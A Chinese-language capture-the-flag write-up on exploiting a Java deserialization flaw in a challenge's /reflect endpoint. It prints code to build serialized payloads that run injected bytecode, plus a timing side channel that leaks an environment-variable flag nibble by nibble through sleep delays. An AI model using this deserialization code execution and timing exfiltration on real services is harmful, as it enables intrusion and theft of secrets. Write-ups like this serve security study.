# 时间盲注：从探测到取 flag

> 由 `wp_tbi.txt` 转换而来，保留原文结构与代码文件名标注。

打开容器有 /cc、/random、/reflect 三道入口，发几条请求测试全部 303 See Other，并发现是Jetty服务器。由于 /reflect 接口提供 latch.jar 的下载，先拉取查看其中的类。
![Carrier.png](trace/Carrier.png)

或者更直接地，用工具反编译：
```bash
java -jar ~/web/java/cfr.jar originals/latch.jar --outputdir source_codes
```

```java title="Carrier.java"
public final class Carrier
implements Serializable {
    private static final long serialVersionUID = 1L;
    private final byte[] code;

    public Carrier(byte[] code) {
        this.code = code;
    }

    private void readObject(ObjectInputStream in) throws Exception {
        in.defaultReadObject();
        String name = Carrier.name(this.code);
        Class type = new Loader().define(name, this.code);
        type.getMethod("open", new Class[0]).invoke(null, new Object[0]);
    }
```

发现其中的 Carrier 类会反序列化上传的内容，将其转换为类对象并执行其中的 open 方法。可以尝试在类对象的 open 方法中中写入一些命令，但当前问题在于回显途径受限。
测试时间盲注是否存在：
```java title="Test.java"
public class Test {
	public static void open() {
		try{ Thread.sleep(3000L); } catch (Throwable e ) {}
	}
}
```

编译，序列化：
```bash
javac -d time_bliad_inject/classes time_blind_inject/codes/Test.java
```

```java title="Gen.java"
  ByteArrayOutputStream bos = new ByteArrayOutputStream();
  try (ObjectOutputStream oos = new ObjectOutputStream(bos)) {
    oos.writeObject(obj);
  }
  System.out.println(java.util.Base64.getEncoder().encodeToString(bos.toByteArray()));
```

```bash
javac -cp originals/latch.jar -d time_bliad_inject/classes time_blind_inject/codes/Gen.java
java -cp originals/latch.jar:time_blind_inject/classes Gen time_blind_inject/classes/Test.class > time_blind_inject/payloads/payload_tes.txt
```

分别向三道门发送：
![test.png](trace/test.png)

发现 /cc、/random 没有执行，而 /reflect 存在时间盲注。因而我们可以如法炮制地向 /reflect 发送 payload 并通过响应时间间接进行判断。
先进行定位，发现环境变量中存在flag，然后直接扫描环境变量读取其中的flag，并通过时间盲注进行回显。回显采取的策略为把每个字符拆成两个 4-bit 半字节，每个半字节用 300ms 一档的时延来表示：
```java title="ScanEnv.java"
      int nib = -1;
      if (val != null && IDX / 2 < val.length()) {
         int ch = val.charAt(IDX / 2);
         nib = (IDX % 2 == 0) ? (ch & 15) : ((ch >> 4) & 15);
      }
      if (nib < 0) { Thread.sleep(9000L); return; }
      Thread.sleep(3000L + 300L * nib);
```

再在本地编写py脚本将响应时间还原成字符并进行拼接：
![time.png](trace/time.png)

这种方法虽然原理简单、操作单一，但在实际操作中可能会面临网络开销抖动大、响应时间不稳定等问题，造成还原的字符时间误差大甚至不准确，因而调试过程十分繁琐。并且时间盲注所花费的时间成本不可忽略，因此虽然在特定情况下可行，但不适合作为该题的正规解法。
![error.png](trace/error.png "失败的尝试")
